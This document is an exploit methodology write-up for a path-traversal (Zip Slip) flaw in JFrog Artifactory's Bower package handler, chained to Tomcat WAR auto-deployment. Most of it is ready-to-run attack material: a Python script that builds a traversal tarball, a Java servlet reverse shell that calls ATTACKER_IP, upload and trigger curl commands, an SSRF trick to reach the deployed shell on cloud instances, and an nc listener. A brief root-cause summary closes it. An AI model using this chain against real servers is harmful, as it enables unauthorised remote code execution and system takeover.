# Bower Package Repository ZipSlip to WAR Auto-Deployment RCE

## Overview

JFrog Artifactory <= 7.12.10 contains Zip Slip in Bower package extraction handler. When "External Dependency Rewrite" enabled on Bower Virtual Repository, `BowerExternalDependenciesHandler.extractBowerPackage()` processes `.tar.gz` without validating path traversal sequences. Authenticated user w/ deploy permissions uploads malicious Bower package that writes WAR to Tomcat's `webapps/` directory → auto-deployed as new web app → unauthenticated RCE.

## Indicators of Vulnerability

- Artifactory <= 7.12.10 (`/artifactory/api/system/version`)
- Bower Virtual Repository w/ "Enable Dependency Rewrite" on
- Authenticated user w/ deploy/write permissions (admin NOT required)
- Artifactory on Tomcat w/ `webapps` auto-deployment enabled (default)
- On JFrog Cloud: port 8081 not externally accessible but reachable via SSRF through Generic Remote Repository

## Exploitation Methodology

### Step 1: Identify Vulnerable Configuration

```
GET /artifactory/api/repositories?type=virtual HTTP/1.1
Authorization: Basic <base64_credentials>
```

Confirm rewrite setting:
```
GET /artifactory/api/repositories/<repo-key> HTTP/1.1
```
Look for `"externalDependenciesEnabled": true`.

### Step 2: Determine Tomcat webapps Path

Default: `/opt/jfrog/artifactory/app/artifactory/tomcat/webapps/`

Traversal sequence from temp dir:
```
../../../../../../../../../../../../../opt/jfrog/artifactory/app/artifactory/tomcat/webapps/rce.war
```

### Step 3: Create Malicious WAR File

```java
@WebServlet("/")
public class ShellServlet extends HttpServlet {
    @Override
    public void doGet(HttpServletRequest request, HttpServletResponse response)
            throws IOException, ServletException {
        Process p = new ProcessBuilder("/bin/sh").redirectErrorStream(true).start();
        Socket s = new Socket("ATTACKER_IP", 12345);
        // pipe process streams to socket
    }
}
```

```bash
javac -cp servlet-api.jar ShellServlet.java
jar -cvf rce.war WEB-INF/classes/ShellServlet.class WEB-INF/web.xml
```

### Step 4: Craft Malicious Bower Package

```python
import tarfile

fname = "rce.tar.gz"
zpath = "../../../../../../../../../../../../../opt/jfrog/artifactory/app/artifactory/tomcat/webapps/rce.war"

tf = tarfile.open(fname, "w:gz")
tf.add("rce.war", zpath)
tf.add("bower.json")   # must be present to trigger handler
tf.close()
```

`bower.json` must reference at least one external dependency:
```json
{
  "name": "test-package",
  "version": "1.0.0",
  "dependencies": {
    "test": "https://target.example.com/owner/package.git#main"
  }
}
```

### Step 5: Upload and Trigger Extraction

```bash
curl -u username:password \
  -T rce.tar.gz \
  "https://target.example.com/artifactory/<bower-virtual-repo>/rce/-/rce-1.0.0.tgz"

curl -u username:password \
  "https://target.example.com/artifactory/<bower-virtual-repo>/rce/-/rce-1.0.0.tgz" -o /dev/null
```

### Step 6: Access Deployed Shell

```bash
# Direct access (port 8081 reachable):
curl http://target.example.com:8081/rce/

# JFrog Cloud (port 8081 blocked) — SSRF via Generic Remote Repository:
# Create Generic Remote repo pointing to http://0.0.0.0:8081
# Then request artifact through that repo
curl -u username:password \
  "https://target.example.com/artifactory/<generic-remote-repo>/shell-trigger"
```

## Validation and Impact Demonstration

### CONFIRM — Verify Path Traversal

```bash
python3 - <<'EOF'
import tarfile
fname = "canary.tar.gz"
zpath = "../canary.txt"
with open("canary.txt", "w") as f:
    f.write("zip-slip-confirmed")
tf = tarfile.open(fname, "w:gz")
tf.add("canary.txt", zpath)
tf.add("bower.json")
tf.close()
EOF
curl -u username:password -T canary.tar.gz \
  "https://target.example.com/artifactory/<bower-virtual-repo>/canary/-/canary-1.0.0.tgz"
curl -u username:password \
  "https://target.example.com/artifactory/<bower-virtual-repo>/canary/-/canary-1.0.0.tgz" -o /dev/null
```

### EXPLOIT — Write WAR to webapps

```bash
for i in $(seq 1 10); do
  STATUS=$(curl -s -o /dev/null -w "%{http_code}" http://target.example.com:8081/rce/)
  echo "Attempt $i: HTTP $STATUS"
  [ "$STATUS" = "200" ] && break
  sleep 2
done
```

### POC — Demonstrate Code Execution

```bash
nc -lvnp 12345
curl http://target.example.com:8081/rce/
# → Reverse shell connects
```

## Key Takeaways

- **Root cause**: `copyEntryToFile()` passes `entry.getName()` directly to `File` constructor w/o sanitizing `../` — classic Zip Slip recurring across Python `tarfile`, Java `ZipInputStream`, etc.
- **Privilege requirement low**: Any authenticated user w/ deploy permissions — not admin — can exploit.
- **Feature-gated but common**: "External Dependency Rewrite" used for mirroring external Bower deps in air-gapped environments.
- **Cloud SSRF chaining**: When Tomcat port 8081 blocked externally, Artifactory's Generic Remote Repository = SSRF primitive to reach deployed payload.
- **Severity**: P1 — authenticated RCE; low-privilege account → OS-level code execution.
